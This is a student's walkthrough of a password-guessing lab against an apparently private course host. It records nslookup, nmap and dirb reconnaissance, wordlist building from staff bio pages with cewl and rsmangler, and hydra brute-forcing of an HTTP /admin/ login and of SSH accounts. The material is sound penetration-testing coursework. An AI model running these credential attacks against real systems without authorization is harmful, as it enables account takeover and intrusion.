# Lab 5.1 - Password Guessing
## Scenario: 10.0.5.21 has a listing of bios that can in turn be used in information gathering.  If successful you can gain access to hidden resources and possibly a login or two.

## NSLookup
* Remember, that trick of using a specific DNS server (the one on shire), to lookup a hostname or reverse lookup an IP address?  The host we are interested in has the IP of 10.0.5.21.  Use nslookup or another comment to determine the actual hostname of the system as provided by DNS.

Deliverable 1.  Provide a screenshot that shows the lookup and reported hostname.
```nslookup 10.0.5.21 10.0.5.22```
Deliverable 1: screenshot of nslookup command

## Password Guessing
* Running some quicker tests to try and uncover a few accounts that may be using easy-to-guess passwords may provide a simple initial foothold.  We will come back to other password-cracking techniques later in the exploit stage - as many of them are more beneficial once you have some access to the systems.

## Class Lab: Hacking the Shire Staff
## Wordlists and Dictionaries
* Password-guessing tools use wordlists/dictionaries to test combinations of usernames and passwords. Many files are available to download but crawling websites is a useful way to gather words/usernames that may be uniquely associated with a particular organization.

## cewl
* The Custom Wordlist Generator(cewl) included in Kali, crawls websites and creates a custom wordlist.  Spend some time reading the man page.  You will need to play with the depth flag to single out a member's biography.  Cewl has some issues and we will work through them as they appear.
* Use cewl to create a custom wordlist for the shire bio pages of Frodo, Pippin, Bilbo and Samwise from http://10.0.5.21/bios.  Make sure you crawl the full page as opposed to the shortened version.
```
cewl -d 1 -v http://10.0.5.21/bios/frodo -w frodoPass.txt
cewl -d 1 -v http://10.0.5.21/bios/pippin -w pippinPass.txt
cewl -d 1 -v http://10.0.5.21/bios/bilbo -w bilboPass.txt
cewl -d 1 -v http://10.0.5.21/bios/samwise -w samwisePass.txt
```
* In the interest of time, we will be making a small list.  To do so:
  * Pay attention to unique/interesting words
  * Passwords will come from Proper Nouns on the bio pages
  * Create a separate wordlist for each staff member member
  * Create a smaller variant of the original where you've trimmed out words that will not likely be a password. (The, and, is, from….)

*****AT THIS POINT, FOR FILE ORGANIZATION I PUT THE NEW TXT FILES IN A WEEK5 > ACTIVITY5.1 FOLDER AND CD'd INTO THAT FOLDER
cd Week5/Activity5.1
* Open the new txt files you made (frodoPass, pippinPass, bilboPass, samwisePass) and filter out everything except proper nouns. 
* Named everything bilboPassSmall.txt, frodoPassSmall.txt, pippinPassSmall.txt, samwisePassSmall.txt

## Mangling the Wordlist
* Making variants of your list of plaintext words is useful.  Cagey users want an easy to remember password but they also want to obfuscate it just a bit to feel secure.
## rsmangler
* rsmangler is a tool that takes wordlists and "mangles" them by adding, leet speak, numbers, years, mix case, special characters and various other flags.
* Read the man page for rsmangler: Note that switches disable certain "mangles"
* Select the 4-5 most unique words for each of the target users (so, create 4 lists total)
* Run rsmangler on each list - in the interest of time
  * password sizes will range from 9-12 characters (use min/max)
  * Ideally, you should have a list under 1,500 entries
  * The linux "wc" command (aka word count) can show you how many lines are in a file
  * Record the command you used
* Here's the instructor's source and mangled wordlist counts, you want to keep yours of similar size or smaller.
```
rsmangler --file bilboPassSmall.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output bilbo.mangled.txt
rsmangler --file frodoPassSmall.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output frodo.mangled.txt
rsmangler --file pippinPassSmall.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output pippin.mangled.txt
rsmangler --file samwisePassSmall.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output samwise.mangled.txt
```
* Use wc -l filename to count amount of words in files
```
wc -l *PassSmall.txt
wc -l *mangled.txt
```
* note:  the list to be mangled needs to have a newline at the bottom of it.  When you look at it in nano, make sure there is a line after the last word.

## Password Guessing
* Target Server: 10.0.5.21
* Deliverable 2.  Using what you have during the reconnaissance modules, run a scan to determine any listening tcp services to include the service versions.  Provide a screenshot of both your command and results.
```nmap -sV 10.0.5.21```

Deliverable 3.  Let's see if we can get a little more information on your website such as hidden directories.  Research the dirb command and run it against the webserver.  Turn off recursion.   Provide a screenshot of anything secret you've found.
```
dirb http://10.0.5.21 -r -w
```

Deliverable 4.  Provide a screenshot that displays a prompt when attempting to access a protected directory.
```
Go to chrome in kali box
enter the following in search bar
10.0.5.21/admin
```
* 💡Kali has multiple tools to script password guessing logins.  Medusa, ncrack and hydra are all options.  Take a few minutes to assess all three tools and pick one.  You've already used hydra so feel free to try another tool, though hydra should work for this lab.

## Cracking the http password
* The usernames for our http password protected case will be just the first names for our characters.  Such as samwise, pippen, bilbo and frodo.
* Start with one of the group member's output lists from rsmangler to try and guess passwords on the target server.  

💣hydra will give you a false positive if you fail to terminate the protected directory with a /  Make sure to test positives with a browser navigating to the the actual site.

Deliverable 5.  For at least 3 shire staff, bypass authentication on the protected directory using the tool of your choice.  Provide screenshot(s) showing the tool execution and the guessed password. (Make sure you validate all of these work)
* used hydra
```
hydra -l bilbo -P bilbo.mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
hydra -l frodo -P frodo.mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
hydra -l pippin -P pippin.mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
hydra -l samwise -P samwise.mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
# commands will take a bit of time to do its thing
```
* Go back to link from Deliverable 4 and test all the passwords
* Deliverable 5: hydra commands + successful logins

## Brute Forcing System Accounts
* Brute-forcing web logins can be much faster than some other services.  SSH, for example, will often tear-down sessions after 3 failed logins which can slow down password guessing attacks.
* The target server also has SSH login accounts for the same staff members though their names are formatted first.lastname. (pippin is a nickname (not a first name) and wouldn't be used) 

* Deliverable 6.  Submit screenshots of your tool of choice reporting successful ssh password guesses of at least 3 member's linux accounts.
* In kali, run these commands in different terminal pages at the same time, each scan should take 2 hrs
```
hydra -l bilbo.baggins -P bilbo.mangled.txt 10.0.5.21 -t 4 ssh
hydra -l frodo.baggins -P frodo.mangled.txt 10.0.5.21 -t 4 ssh
hydra -l peregrin.took -P pippin.mangled.txt 10.0.5.21 -t 4 ssh
hydra -l samwise.gamgee -P samwise.mangled.txt 10.0.5.21 -t 4 ssh



ssh bilbo.baggins@10.0.5.21
ssh frodo.baggins@10.0.5.21
ssh peregrin.took@10.0.5.21
ssh samwise.gamgee@10.0.5.21

```




cd Week5/Activity5.1


